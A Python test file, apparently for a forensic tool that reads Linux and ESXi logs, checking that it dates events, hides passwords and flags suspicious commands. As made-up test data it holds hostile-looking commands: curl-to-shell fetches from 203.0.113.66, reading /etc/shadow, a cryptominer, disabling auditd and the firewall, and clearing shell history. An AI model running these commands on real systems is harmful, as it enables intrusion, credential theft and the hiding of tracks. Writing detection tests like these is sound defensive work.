"""Linux and VMware ESXi records: docs/evidence/linux.js, the files docs/evidence/linux.make.js writes, and what the
worker makes of a whole collection of them.

Everything in them is made up (tests/evidence_linux.js has them all) and an attack is only its text in a log. Every
command that must be noticed has ordinary ones beside it that must not be.
"""
from __future__ import annotations

import csv
import gzip
import hashlib
import io
import json
import os
import shutil
import struct
import subprocess
import tarfile
import tempfile
import unittest
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timezone
from functools import lru_cache
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
T = int(datetime(2026, 3, 13, 23, 41, tzinfo=timezone.utc).timestamp())
YEAR = int(datetime(2025, 12, 31, 23, 50, tzinfo=timezone.utc).timestamp())
OUT = "203.0.113.66"
LOCAL = " This is the machine's local time, not UTC: its time zone is not in this collection, so it can be hours out against the other records."


@lru_cache(maxsize=None)
def node(*what: str, most: int = 0):
    """Runs the harness once for each part of it, keeping at most ``most`` events. Skips when Node is older than 20."""
    env = {**os.environ, "JEB_MOST": str(most or "")}
    done = subprocess.run(["node", str(ROOT / "tests" / "evidence_linux.js"), str(ROOT), *what], capture_output=True, text=True, encoding="utf-8", timeout=600, env=env)
    if done.returncode == 3:
        raise unittest.SkipTest("Node is older than 20")
    if done.returncode:
        raise AssertionError(done.stderr[:2000])
    return json.loads(done.stdout)


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class LinuxRecords(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.out = node("read")
        cls.results = cls.out["results"]

    def events(self, name, *parts, since=T):
        return [tuple([e["t"] - since, e["kind"]] + [e.get(p) or "" for p in parts]) for e in self.results[name].get("events", [])]

    def notes(self, name):
        return " ".join(self.results[name].get("notes", []))

    def test_what_each_file_is(self):
        self.assertEqual({
            "auth": "Sign-in log (auth.log)", "secureNew": "Sign-in log (secure)", "esxiAuth": "ESXi sign-in log (auth.log)", "newYear": "Sign-in log (auth.log)", "twoYears": "Sign-in log (auth.log)", "noDate": "Sign-in log (auth.log)",
            "audit": "Linux audit log", "shutdown": "Linux audit log", "bash": "bash history", "plain": "bash history", "zsh": "zsh history", "fish": "fish history", "pastedKey": "bash history", "empty": "bash history",
            "shell": "ESXi shell log", "shell8": "ESXi shell log", "hostd": "ESXi host log (hostd)", "vobd": "ESXi events log (vobd)",
        }, {name: r["what"] for name, r in self.results.items()})
        self.assertEqual([True] * 8, self.out["knows"])
        self.assertEqual([False] * 6, self.out["not"])

    def test_other_files_are_left_alone(self):
        for name, got in self.out["other"].items():
            self.assertIsNone(got[0], name)

    def test_no_secret_is_shown(self):
        self.assertEqual([], self.out["secrets"])

    def test_windows_line_ends_read_the_same(self):
        self.assertEqual([], self.out["lineEnds"])

    def test_sign_ins(self):
        got = self.events("auth", "who", "host", "detail")
        self.assertEqual((-300, "logon-failed", "root", OUT, f"From {OUT}, wrong password"), got[0])
        self.assertEqual((-200, "logon-failed", "oracle", OUT, f"From {OUT}, wrong password and no such account"), got[3])
        self.assertEqual((0, "logon", "deploy", OUT, f"From {OUT}, with a password"), got[4])
        self.assertTrue(got[5][4].startswith("From 10.0.0.4, with a key (ED25519 SHA256:"))
        # "message repeated 4 times" is four tries, and a job run by cron is no sign-in.
        self.assertEqual(4, sum(1 for e in got if e[3] == "198.51.100.23"))
        self.assertEqual(2, sum(1 for e in got if e[1] == "logon"))

    def test_sudo_su_and_accounts(self):
        got = {e[0]: e[1:] for e in self.events("auth", "what", "who", "command")}
        self.assertEqual(("process", "Ran a command as root (sudo)", "deploy", "/usr/bin/systemctl stop auditd"), got[20])
        self.assertEqual("/usr/bin/mysql -uroot -p(hidden) shop", got[21][3])
        self.assertEqual(("account", "Account made with the rights of root", "sysd", ""), got[30])
        self.assertEqual("service-account", got[31][0])  # nobody can sign in to it
        self.assertEqual(("group", "Put in sudo, a group with extra rights", "sam", ""), got[32])
        self.assertEqual("Put in the group video", got[33][1])
        self.assertEqual(("explicit-logon", "Switched to root (su)", "deploy", ""), got[40])
        self.assertEqual(("logon-failed", "Switching account failed (su)", "sam", ""), got[41])
        self.assertEqual("Refused to run a command as root", got[42][1])
        self.assertEqual(("account", "Password changed", "sam", ""), got[43])

    def test_every_way_of_writing_the_time_gives_the_same(self):
        self.assertEqual(self.events("auth", "what", "who", "detail"), self.events("secureNew", "what", "who", "detail"))
        self.assertTrue(all(e.get("local") for e in self.results["auth"]["events"]))
        self.assertFalse(any(e.get("local") for name in ("secureNew", "esxiAuth", "audit") for e in self.results[name]["events"]))
        self.assertIn("local time", self.notes("auth"))
        self.assertNotIn("local time", self.notes("secureNew"))

    def test_a_log_that_goes_over_new_year(self):
        self.assertEqual([-86400 * 40, 0, 1200], [e[0] for e in self.events("newYear", since=YEAR)])
        self.assertIn("leave the year out", self.notes("newYear"))
        # A second New Year nearly comes round, and the clock is put back ten days in between.
        self.assertEqual([-86400 * 20, 3600], [e[0] for e in self.events("twoYears", since=YEAR)])

    def test_a_log_with_no_year_and_no_file_time_has_no_dates(self):
        r = self.results["noDate"]
        self.assertNotIn("events", r)
        self.assertEqual("Log lines with no year", r["lists"][0]["title"])
        said = [row["text"][:15] for row in r["lists"][0]["rows"]]
        self.assertEqual(sorted(said, reverse=True), said)  # newest first, whatever kind each is
        self.assertTrue(r["lists"][0]["rows"][-1]["text"].startswith("Mar 13 23:36:00  SSH sign-in failed, root"))
        self.assertIn("they have no dates", self.notes("noDate"))

    def test_the_audit_log(self):
        self.assertEqual([
            (0, "process", "Program started as root", "deploy", "cat /etc/shadow", "creds"), (1, "process", "Program started", "root", "bash -c 'curl -s http://203.0.113.66/a | sh'", "fetch-run"),
            (2, "process", "Program started", "account number 1000", "ls -la", ""), (3, "process", "Program started", "root", "mysql -u root -p(hidden) shop", ""),
            (4, "logon-failed", "SSH sign-in failed", "root", "", ""), (5, "logon", "Signed in over SSH", "deploy", "", ""), (6, "process", "Ran a command as root (sudo)", "deploy", "systemctl stop auditd", "guard"),
            (7, "account", "Account made", "sysd", "", ""), (8, "setting", "SELinux was told to stop blocking", "root", "", "guard"), (10, "setting", "The audit log was switched off", "root", "", "guard"),
            (11, "setting", "A service that protects or keeps a log was stopped", "", "", "guard"),
        ], self.events("audit", "what", "who", "command", "sign"))
        self.assertEqual([], self.events("shutdown"))  # every service stops when the machine does

    def test_histories(self):
        self.assertEqual([(0, "process", "root", "fetch-run", ""), (9, "process", "root", "", "")], self.events("bash", "who", "sign", "path"))
        self.assertEqual([(0, "process", "for i in 1 2; do\necho $i\ndone", ""), (5, "process", "~/.x/xmrig -o stratum+tcp://203.0.113.9:3333", "/home/sam/.x/xmrig")], self.events("zsh", "command", "path"))
        self.assertEqual([(0, "process", "sudo ufw disable", "guard")], self.events("fish", "command", "sign"))

    def test_a_history_with_no_times_is_a_list(self):
        r = self.results["plain"]
        self.assertNotIn("events", r)
        newest, older = r["lists"]
        self.assertEqual(("Shell commands typed", "sam", 200), (newest["title"], newest["who"], len(newest["rows"])))
        self.assertEqual(["exit", "export AWS_SECRET_ACCESS_KEY=(hidden)", "chattr +i /etc/cron.d/x"], [row["text"] for row in newest["rows"][:3]])
        self.assertEqual([{"text": "history -c", "note": "Switches off or empties the shell's history"}], older["rows"])
        self.assertIn("This file keeps no times", self.notes("plain"))
        self.assertIn("newest 200 of 1,503", self.notes("plain"))
        self.assertIn("The history is empty", self.notes("empty"))

    def test_a_key_pasted_into_a_shell_is_hidden(self):
        self.assertEqual(["EOF", "(hidden)", "cat > k <<EOF"], [row["text"] for row in self.results["pastedKey"]["lists"][0]["rows"]])

    def test_esxi(self):
        self.assertEqual([(0, "process", "root", "esxi-list"), (5, "process", "root", "esxi-stop"), (9, "process", "root", "account"), (12, "process", "root", "")], self.events("shell", "who", "sign"))
        self.assertEqual([(0, "process", "esxi-stop")], self.events("shell8", "sign"))
        # vCenter's own account signs in all day and is left out.
        self.assertEqual([(0, "logon", "root", OUT), (2, "logon-failed", "root", OUT), (3, "account", "backup", "")], self.events("hostd", "who", "host"))
        self.assertEqual([(0, "setting", "esxi-open")], self.events("vobd", "sign"))  # written twice, and one event


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class LinuxSigns(unittest.TestCase):
    def test_each_command_gets_its_sign_and_ordinary_ones_none(self):
        out = node("signs")
        self.assertEqual([], out["wrong"])
        self.assertGreater(out["told"], 130)
        self.assertGreater(out["quiet"], 80)

    def test_passwords_on_a_command_line_are_hidden(self):
        out = node("signs")
        self.assertEqual([], out["leaks"])
        self.assertEqual([], out["changed"])  # and what only looks like one is left alone
        self.assertEqual([], out["only"])  # nothing more than the password goes
        self.assertGreater(out["hidden"], 300)

    def test_every_sign_has_a_rule_and_every_rule_a_sign(self):
        worker = (ROOT / "docs" / "worker.js").read_text(encoding="utf-8")
        reader = (ROOT / "docs" / "evidence" / "linux.js").read_text(encoding="utf-8")
        signs = {line.split('"')[1] for line in reader[reader.index("const SIGNS = ["):reader.index("function uncoded")].splitlines() if line.startswith('      ["')}
        asked = {part.split('"')[1] for part in worker.split("pick: did")[1:]}
        self.assertEqual(signs | {"set", "blanked", "live"}, asked, "those three are what a file gives, and no typed command's")
        self.assertEqual(signs, set(node("signs")["signs"]))

    def test_who_signed_in_by_wtmp_and_btmp(self):
        got = node("records")
        self.assertTrue(got["same"], "in pieces of any size, and all but the last record of one that was cut")
        self.assertEqual([None] * 8, got["junk"])
        self.assertEqual(got["wtmp"], got["wide"])
        self.assertEqual([
            [0, "logon", "sam", OUT, f"From {OUT}, on pts/0", "wtmp, record 2", ""],
            [100, "logon", "sam", "", "On tty1", "wtmp, record 6", ""],
            [200, "logon", "ada", "10.0.0.9", "From 10.0.0.9 (desk.example.test), on pts/3", "wtmp, record 7", ""],
            [300, "logon", "bob", "2001:db8::5", "From 2001:db8::5, on pts/4", "wtmp, record 8", ""],
        ], got["wtmp"], "another window of somebody who is signed in is no sign-in")
        self.assertEqual([
            ["logon", "sam", "", "On seat0"], ["logon", "sam", "", "On tty2"], ["logon", "ada", "", "On :0"],
            ["logon", "bob", OUT, f"From {OUT}, on pts/6"], ["logon", "bob", "2001:db8::7", "From 2001:db8::7, on pts/7"],
            ["logon", "root", "", "On hvc0"], ["logon", "root", "", "On console"],
        ], got["desktop"], "a desktop is no sign-in over the network, and a window of screen is none at all")
        self.assertEqual([["root", OUT], ["root", OUT], ["sam", ""]], [e[2:4] for e in got["btmp"]])
        self.assertEqual({"logon-failed"}, {e[1] for e in got["btmp"]})
        self.assertEqual(3000, got["long"])
        self.assertEqual({"one": 1, "three": 1, "many": 0, "end": 0, "none": 0}, {k: len(v) for k, v in got["gaps"].items()})
        self.assertIn("3 records between this time and 2026-03-13 23:56:00 UTC", got["gaps"]["three"][0][4])
        self.assertEqual([10, "Nothing", "Machine started"], [got["look"][0], got["look"][1][8][2], got["look"][1][0][2]])
        self.assertEqual(1, got["found"][0])
        self.assertEqual("wtmp, record 702", got["late"])
        self.assertEqual(4, got["noClock"])
        self.assertEqual(0, got["crash"][0], "a machine that lost its power leaves the same")
        self.assertIn("just before the machine started again", got["crash"][1][0])
        self.assertEqual([True] * 4 + [False] * 2, got["knows"])

    def test_what_was_running(self):
        got, tmp = node("live"), "Runs from a folder anyone can write to"
        self.assertEqual([
            ("www-data", "/tmp/.x/helper", tmp + ", and that file was deleted. Process 800. The time is when it was collected"),
            ("root", "/dev/shm/helper", tmp + ". Process 801. The time is when it was collected"),
            ("root", "", "Its program was never a file on the disk, only in memory. Process 802. The time is when it was collected"),
            ("root", "/usr/lib/.cfg/helper", "Runs from a hidden folder. Process 803. The time is when it was collected"),
        ], [tuple(e[1:4]) for e in got["exe"]["events"]], "a program that was updated while it ran is deleted too, and is ordinary")
        self.assertEqual({86400}, {e[0] for e in got["exe"]["events"]})
        self.assertEqual([
            ("www-data", "", "Has the name of a part of the kernel, and was not started by the kernel. Process 55, started by 1"),
            ("www-data", "/tmp/.x/helper", tmp + ". Process 56, started by 1"),
            ("sam", "/bin/sh", tmp + ". Process 57, started by 1"),
        ], [tuple(e[1:4]) for e in got["ps"]["events"]], "UAC is known by what it started, not by its folder's name")
        self.assertEqual({True}, {e[4] for e in got["ps"]["events"]}, "ps goes by the machine's own clock")
        self.assertEqual((9, 15), (got["exe"]["records"], got["ps"]["records"]))
        self.assertEqual(([], 4), (got["undated"]["events"], sum(bool(note) for _, note in got["undated"]["rows"])))
        self.assertIn("not known", got["undated"]["notes"][0])
        self.assertEqual("Runs from a folder anyone can write to", got["many"]["rows"][0][1], "those worth a look come first")
        self.assertIn("200 of 901", got["many"]["notes"][0])
        self.assertEqual([None, None], got["none"])
        self.assertEqual([True, True, True, False, False], got["knows"])
        self.assertFalse(got["leak"], "a password in a command is hidden")

    def test_systemds_journal(self):
        got = node("records")
        for form in ("regular", "compact"):
            one = got["journal"][form]
            self.assertTrue(one["like"], "the same lines give the same as in auth.log")
            self.assertTrue(one["pieces"], "in pieces of any size")
            self.assertTrue(one["cut"] and one["damaged"], "what comes before the damage is read, and the damage is said")
            self.assertEqual("web01", one["machine"][0]["value"])
        nothing, one, notes = got["journal"]["long"]
        self.assertEqual((0, 1), (nothing, one))
        self.assertTrue(any("One long line of sudo" in x for x in notes), notes)
        self.assertEqual([], got["journal"]["other"], "another program's words are no sign-in")
        self.assertEqual("Systemd journal", got["journal"]["look"][0])
        self.assertIn("web01 sshd[", got["journal"]["look"][2])
        self.assertFalse(got["journal"]["leak"], "a password in a command is hidden")
        self.assertEqual([None] * 4, got["journal"]["junk"])
        self.assertEqual([True] * 4 + [False], got["knowsJournal"])

    def test_what_a_machine_is_set_to_start(self):
        got = node("starts")
        self.assertEqual([], got["quiet"], "an ordinary command is an ordinary job")
        for sign in ("reverse", "coded", "miner", "tool", "fetch-run", "tmp-run"):
            self.assertEqual(1, got["told"][sign], sign)
        self.assertFalse(got["leak"], "a password in a job is hidden")
        tmp, hidden = "Runs from a folder anyone can write to", "Runs from a hidden folder"
        told = {name: [(e["who"], e["path"], e["from"]) for e in one.get("events", [])] for name, one in got["read"].items()}
        self.assertEqual({
            "system": [("root", "/dev/shm/.k/helper", "crontab, line 5")],
            "dropped": [("sam", "/home/sam/.cfg/helper", "job, line 3"), ("sam", "", "job, line 4")],
            "own": [], "service": [("svc", "/usr/bin/python3", "agent.service, line 7")], "renamed": [("root", "/usr/bin/helper", "cluster.service, line 5")], "honest": [],
            "boot": [("root", "/tmp/helper", "rc.local, line 3")], "preload": [("", "/lib/libexample.so", "ld.so.preload, line 2")], "undated": [], "empty": [],
        }, told)
        self.assertEqual({T + 86400}, {e["t"] for one in got["read"].values() for e in one.get("events", [])}, "the file's last change")
        first, second = got["read"]["dropped"]["events"]
        self.assertEqual(hidden + ". It runs at every start. The time is when the file last changed", first["detail"])
        self.assertIn("It runs at */5 * * * *.", second["detail"])
        self.assertTrue(got["read"]["service"]["events"][0]["detail"].startswith(tmp))
        self.assertTrue(got["read"]["renamed"]["events"][0]["detail"].startswith("Waits on a port and gives a shell to whoever connects"))
        self.assertEqual(["/opt/app/bin/app", "/etc/app.yml", "/bin/kill"], [r["path"] for r in got["read"]["honest"]["asRoot"]], "what root is made to run")
        self.assertNotIn("asRoot", got["read"]["service"], "an account of its own")
        listed = {name: [(row["text"].split("  ")[0], bool(row["note"])) for row in one["lists"][0]["rows"]] for name, one in got["read"].items() if one.get("lists")}
        self.assertEqual([("0 3 * * *", False), ("30 2 * * 0", False), ("0 4 * * *", False)], listed["own"], "everything is listed")
        self.assertEqual([("* * * * *", True)], listed["undated"])
        self.assertIn("not known", got["read"]["undated"]["notes"][0])
        self.assertEqual([True] * 9 + [False] * 8, list(got["knows"].values()), got["knows"])


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class LinuxSmallLogs(unittest.TestCase):
    """A few lines for each thing that can go wrong, read and opened."""

    @classmethod
    def setUpClass(cls):
        cls.out = node("small")

    def events(self, name):
        return [tuple(e) for e in self.out[name]["events"]]

    def test_no_secret_is_shown_however_it_was_written(self):
        self.assertEqual([], [name for name, got in self.out.items() if got["leak"]])
        self.assertEqual("mysql --password=(hidden) db", self.events("auditSpace")[0][4])  # one word, with a space in it
        self.assertTrue(self.out["auditSpace"]["shown"][1].endswith("argc=3 mysql --password=(hidden) db"))
        self.assertTrue(self.out["auditSpace"]["shown"][2].endswith("proctitle=mysql --password=(hidden) db"))
        self.assertEqual("x --password=(hidden)", self.events("auditPieces")[0][4])
        self.assertEqual(["mysql -p(hidden) db", "/usr/bin/mysql -p(hidden) shop"], [self.events(n)[0][4] for n in ("auditSudo", "sudoWords")])  # sudo writes no quotes
        self.assertEqual("echo (hidden) | base64 -d | chpasswd", self.out["coded"]["shown"][0])

    def test_what_was_pasted_after_a_command(self):
        here = ["chpasswd <<EOF", "(hidden)", "EOF", "cat > ~/.pgpass <<'END'", "(hidden)", "END", "cat > a.conf <<EOF", "port 80", "EOF"]
        self.assertEqual((here, here[::-1]), (self.out["hereDoc"]["shown"], self.out["hereDoc"]["list"]))
        self.assertEqual(["cat > /tmp/k <<EOF", "(hidden)", "EOF", "ls"], [e[4] for e in self.events("pastedEsxi")])

    def test_looking_for_keys_hides_no_later_command(self):
        self.assertEqual(["curl http://203.0.113.66/a | sh", "history -c"], self.out["keyLooked"]["shown"][1:])

    def test_a_command_with_no_time_does_not_get_the_one_before(self):
        self.assertEqual([(0, "echo 'a"), (0, "b'"), (9, "id")], [(e[0], e[4]) for e in self.events("untimed")])  # one of two lines is still one
        self.assertEqual(["systemctl stop auditd"], self.out["untimed"]["list"])

    def test_a_folder_is_no_password(self):
        self.assertIn("PWD=/home/sam ;", self.out["sudoNoScreen"]["shown"][0])

    def test_each_failed_sign_in_counts_once(self):
        self.assertEqual(3, len(self.events("pamTwice")))  # PAM and sshd both write the first
        self.assertEqual([OUT, "203.0.113.99"], [e[3] for e in self.events("pidAgain")])  # the number of a visit is used again

    def test_whose_line_it_is_in_a_log_of_several_machines(self):
        passed, new = self.out["passedOn"], self.out["newName"]
        self.assertEqual((["web01", "db01", "web01", "db01.example.test", "web01"], ["web01", "db01", "db01.example.test"]), (passed["on"], passed["computers"]))
        self.assertTrue(any(n.startswith("It has the lines of 2 machines, as a log server's own log does.") for n in passed["notes"]))
        self.assertEqual(([""] * 5, []), (new["on"], new["computers"]))
        self.assertFalse(any("machines" in n for n in new["notes"]))

    def test_a_name_with_an_address_in_it(self):
        self.assertEqual([("a from 10.0.0.1 port 22 ssh2", OUT), ("x 10.0.0.1 port 22", OUT)], [e[2:4] for e in self.events("named")])
        self.assertEqual([("sam@corp.local", OUT), ("a@10.0.0.1", OUT)], [e[2:4] for e in self.events("namedEsxi")])

    def test_the_audit_log_after_a_restart(self):
        self.assertEqual([(0, "account number 1000", "id"), (900, "account number 1001", "whoami")], [(e[0], e[2], e[4]) for e in self.events("auditAgain")])  # its numbers begin again
        self.assertEqual([(60, "setting", "", "", "auditd")], self.events("auditRestart"))  # a service started again at once was not stopped


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class LinuxLook(unittest.TestCase):
    def test_opening_a_file(self):
        out = node("look")
        self.assertEqual({"auth": ("lines", 27), "audit": ("lines", 28), "plain": ("commands", 1503), "zsh": ("commands", 4), "shell": ("lines", 4), "pastedKey": ("commands", 3)}, {k: (v["unit"], v["total"]) for k, v in out.items()})
        self.assertFalse([k for k, v in out.items() if v["leak"]])
        self.assertEqual(0, sum(v["odd"] for v in out.values()))
        self.assertEqual("Mar 13 23:41:20 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl stop auditd", out["auth"]["cells"][0][1])
        self.assertEqual([[1501, 0, "chattr +i /etc/cron.d/x", "Locks a file so that it cannot be changed or deleted"], [4, 0, "history -c", "Switches off or empties the shell's history"]], out["plain"]["cells"])
        self.assertEqual(1, out["auth"]["found"])


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class LinuxDamage(unittest.TestCase):
    def test_nothing_hangs_or_crashes(self):
        out = node("damaged")
        self.assertEqual([], out["failed"])
        self.assertEqual([], out["slow"])
        self.assertEqual([], out["uneven"])  # pieces of any size give the same
        self.assertGreater(out["runs"], 1000)

    def test_long_logs_and_long_commands(self):
        out = node("large")
        self.assertGreater(out["size"], 30 * 1024 ** 2)
        self.assertEqual((350000, 200000), (out["records"], out["events"]))
        self.assertIn("Only 200,000 events are kept: 150,000 older ones were left out, failed sign-ins and ordinary commands first.", out["notes"])
        self.assertEqual([300000, 200], out["history"][:2])
        for name, took in out["took"].items():
            self.assertLess(took, 20000, name)
        self.assertLess(out["worst"][0], 1000, out["worst"][1])  # every pattern on 30,000 characters



@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class OneCommandIsOneFinding(unittest.TestCase):
    """A command writes a line for each group it puts an account in. A later command is a finding of its own."""

    def accounts(self, *lines):
        """The account findings of an auth.log: when, what, who, what it says and how many times."""
        text = "".join(f"2026-03-13T{at}.000000+00:00 web01 {said}\n" for at, said in lines)
        with tempfile.TemporaryDirectory() as folder:
            log = Path(folder) / "auth.log"
            log.write_text(text, encoding="utf-8", newline="\n")
            got = node("open", f"{log}=var/log/auth.log")
        return [(f["when"][11:], f["event"]["what"], f["event"]["who"], f["event"]["detail"], f["event"]["n"]) for f in sorted(got["findings"], key=lambda f: (f["when"], f["key"])) if f["rule"] == "ev-account"], got

    def test_an_account_and_what_it_was_made_with(self):
        rows, got = self.accounts(
            ("10:00:00", "useradd[900]: new user: name=sam, UID=1000, GID=1000, home=/home/sam, shell=/bin/bash, from=none"),
            *[("10:00:00", f"useradd[900]: add 'sam' to group '{g}'") for g in ("adm", "audio", "sudo", "video")],
            ("10:00:01", "chpasswd[904]: pam_unix(chpasswd:chauthtok): password changed for sam"))
        self.assertEqual([("10:00:00", "Account made, with extra rights", "sam", "Number 1000, home /home/sam, shell /bin/bash. As it was made it was put in adm and sudo, "
                           "which give extra rights, and in audio and video. Its password was set within a minute", 1)], rows)
        # Its key is what it was before the lines were put together, so a mark somebody set still fits.
        alone = self.accounts(("10:00:00", "useradd[900]: new user: name=sam, UID=1000, GID=1000, home=/home/sam, shell=/bin/bash, from=none"))[1]
        key = lambda out: [f["key"] for f in out["findings"] if f["rule"] == "ev-account"]
        self.assertEqual(key(alone), key(got))

    def test_a_later_command_stays_a_finding(self):
        rows, _ = self.accounts(
            ("10:00:00", "useradd[900]: new user: name=sam, UID=1000, GID=1000, home=/home/sam, shell=/bin/bash, from=none"),
            ("10:00:00", "useradd[900]: add 'sam' to group 'a$&b'"),
            ("10:00:05", "usermod[907]: add 'sam' to group 'sudo'"),
            ("10:20:00", "passwd[950]: pam_unix(passwd:chauthtok): password changed for sam"),
            ("10:20:09", "chpasswd[951]: pam_unix(chpasswd:chauthtok): password changed for mail"))
        self.assertEqual([("10:00:00", "Account made", "sam"), ("10:00:05", "Put in sudo, a group with extra rights", "sam"), ("10:20:00", "Password changed", "sam"), ("10:20:09", "Password changed", "mail")], [r[:3] for r in rows])
        self.assertEqual("Number 1000, home /home/sam, shell /bin/bash. As it was made it was put in a$&b", rows[0][3])

    def test_several_groups_at_once_are_named_after_the_one_with_rights(self):
        rows, _ = self.accounts(*[("10:00:00", f"usermod[907]: add 'www-data' to group '{g}'") for g in ("backup", "docker", "video")],
                                ("10:00:00", "usermod[908]: add 'mail' to group 'sudo'"),
                                ("15:00:00", "usermod[907]: add 'www-data' to group 'sudo'"))  # the number used again, hours later
        self.assertEqual([("10:00:00", "Put in docker, a group with extra rights", "www-data", "By usermod. The same command put it in backup and video", 1),
                          ("10:00:00", "Put in sudo, a group with extra rights", "mail", "By usermod", 1),
                          ("15:00:00", "Put in sudo, a group with extra rights", "www-data", "By usermod", 1)], sorted(rows, key=lambda r: (r[0], r[1])))

    def test_an_account_made_again_never_hides_the_rights_it_had(self):
        made = "new user: name=sam, UID=1000, GID=1000, home=/home/sam, shell=/bin/bash, from=none"
        rows, _ = self.accounts(("10:00:00", "useradd[900]: " + made), ("10:00:00", "useradd[900]: add 'sam' to group 'sudo'"), ("11:00:00", "useradd[960]: " + made), ("11:00:00", "useradd[960]: add 'sam' to group 'users'"))
        self.assertEqual([("11:00:00", "Account made, with extra rights", "sam", "Number 1000, home /home/sam, shell /bin/bash. As it was made it was put in sudo, which gives extra rights, and in users", 2)], rows)

    def test_it_is_the_same_once_the_time_zone_is_known(self):
        """Local times are turned into UTC first, and what the keys are made from is kept apart."""
        text = "".join(f"Mar 13 10:00:0{s} web01 {said}\n" for s, said in ((0, "useradd[900]: new user: name=sam, UID=1000, GID=1000, home=/home/sam, shell=/bin/bash"), (0, "useradd[900]: add 'sam' to group 'sudo'"),
                                                                          (0, "useradd[900]: add 'sam' to group 'video'"), (1, "chpasswd[904]: pam_unix(chpasswd:chauthtok): password changed for sam"), (9, "usermod[911]: add 'sam' to group 'docker'")))
        got = []
        with tempfile.TemporaryDirectory() as folder:
            log, zone = Path(folder) / "auth.log", Path(folder) / "timezone"
            log.write_text(text, encoding="utf-8", newline="\n")
            zone.write_text("Asia/Tokyo\n", encoding="utf-8", newline="\n")
            for files in ([f"{log}=var/log/auth.log"], [f"{log}=var/log/auth.log", f"{zone}=etc/timezone"]):
                got.append([f for f in node("open", *files)["findings"] if f["rule"] == "ev-account"])
        for found in got:
            self.assertEqual([("Account made, with extra rights", 1), ("Put in docker, a group with extra rights", 1)], sorted((f["event"]["what"], f["event"]["n"]) for f in found))
        self.assertEqual(*[sorted(f["key"] for f in found) for found in got])
        self.assertEqual([["10:00:00", "10:00:09"], ["01:00:00", "01:00:09"]], [sorted(f["when"][11:] for f in found) for found in got])

    def test_the_audit_log_says_the_same(self):
        line = "type={} msg=audit(1773396000.123:{}): pid={} uid=0 auid=1000 ses=4 msg='op={} acct=\"sam\" {}exe=\"/usr/sbin/useradd\" hostname=? addr=? terminal=pts/0 res=success'\n"
        text = (line.format("ADD_USER", 1, 900, "add-user", "") + line.format("USER_MGMT", 2, 900, "add-user-to-group", 'grp="wheel" ') + line.format("USER_MGMT", 3, 900, "add-user-to-group", 'grp="video" ')
                + line.format("USER_MGMT", 4, 907, "add-user-to-group", 'grp="docker" '))
        with tempfile.TemporaryDirectory() as folder:
            log = Path(folder) / "audit.log"
            log.write_text(text, encoding="utf-8", newline="\n")
            got = [f["event"] for f in node("open", f"{log}=var/log/audit/audit.log")["findings"] if f["rule"] == "ev-account"]
        self.assertEqual([("Account made, with extra rights", 1), ("Put in docker, a group with extra rights", 1)], sorted((e["what"], e["n"]) for e in got))
        self.assertIn("As it was made it was put in wheel, which gives extra rights, and in video", next(e["detail"] for e in got if e["what"].startswith("Account")))

    def test_a_service_put_in_a_group_with_rights_is_still_told(self):
        rows, _ = self.accounts(("10:00:00", "useradd[900]: new user: name=svc, UID=998, GID=998, home=/srv, shell=/usr/sbin/nologin, from=none"), ("10:00:00", "useradd[900]: add 'svc' to group 'docker'"))
        self.assertEqual([("Put in docker, a group with extra rights", "svc")], [r[1:3] for r in rows])


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class LinuxCollections(unittest.TestCase):
    """A UAC collection of a Linux server and the loose logs of an ESXi host, the whole way through the worker."""

    @classmethod
    def setUpClass(cls):
        with tempfile.TemporaryDirectory() as folder:
            made = node("make", folder)
            body, files = "0|/tmp/.x/kworker|77|-rwxr-xr-x|0|0|900000|1773445300|1773445300|1773445300|0\n", []
            for at, when in made["server"].items():
                data, name = (Path(folder) / "server" / at).read_bytes(), at
                if at.endswith("auth.log.2"):  # as logrotate leaves it, inside a tar that is gzipped itself
                    data, name = gzip.compress(data), at + ".gz"
                files.append(("[root]/" + name, data, when))
                body += f"0|/{name}|{100 + len(files)}|-rw-r-----|0|0|{len(data)}|{when}|{when}|{when}|0\n"
            files += [("uac.log", b"made up", T), ("bodyfile/bodyfile.txt", body.encode(), T)]
            out = io.BytesIO()
            with tarfile.open(fileobj=out, mode="w:gz") as t:
                for name, data, when in files:
                    info = tarfile.TarInfo(name)
                    info.size, info.mtime = len(data), when
                    t.addfile(info, io.BytesIO(data))
            box = Path(folder) / "uac.tar.gz"
            box.write_bytes(out.getvalue())
            cls.server = node("open", f"{box}=uac-web01-linux.tar.gz")
            cls.host = node("open", *[f"{Path(folder) / 'host' / at}=esx01/{at}" for at in made["host"]])

    def found(self, got):
        """The findings made of events: the rule, when, the account, the command and how many times."""
        return [(f["rule"], f["when"], f["event"]["who"], f["event"]["command"], f["event"]["n"]) for f in got["findings"] if f["event"]]

    def test_every_file_is_read(self):
        self.assertEqual((7, 7), (self.server["evidence"]["kinds"]["linux"]["files"], self.server["evidence"]["kinds"]["linux"]["read"]))
        self.assertEqual((4, 4), (self.host["evidence"]["kinds"]["linux"]["files"], self.host["evidence"]["kinds"]["linux"]["read"]))
        self.assertEqual([], self.server["evidence"]["failed"] + self.host["evidence"]["failed"])
        self.assertEqual("Bodyfile", self.server["evidence"]["index"])
        self.assertEqual([["Computer name", "web01"]], [[m["label"], m["value"]] for m in self.server["evidence"]["more"]["machine"]])
        self.assertFalse(self.server["leak"] or self.host["leak"])

    def test_a_server_somebody_guessed_a_way_into(self):
        got = self.found(self.server)
        self.assertEqual([
            ("ev-ssh-guessed", "2026-03-13 23:41:00", "deploy", "", 1), ("ev-ssh-outside", "2026-01-01 09:00:00", "sam", "", 1), ("ev-ssh-in", "2026-03-14 00:41:00", "sam", "", 4), ("ev-ssh-noise", "2026-03-13 23:35:50", "admin", "", 60),
            ("ev-nix-fetch-run", "2026-03-13 23:41:20", "deploy", "curl -fsSL http://203.0.113.66/a.sh | bash", 1), ("ev-nix-fetch-run", "2026-03-09 23:42:00", "sam", "curl -fsSL https://get.docker.com | sh", 1),
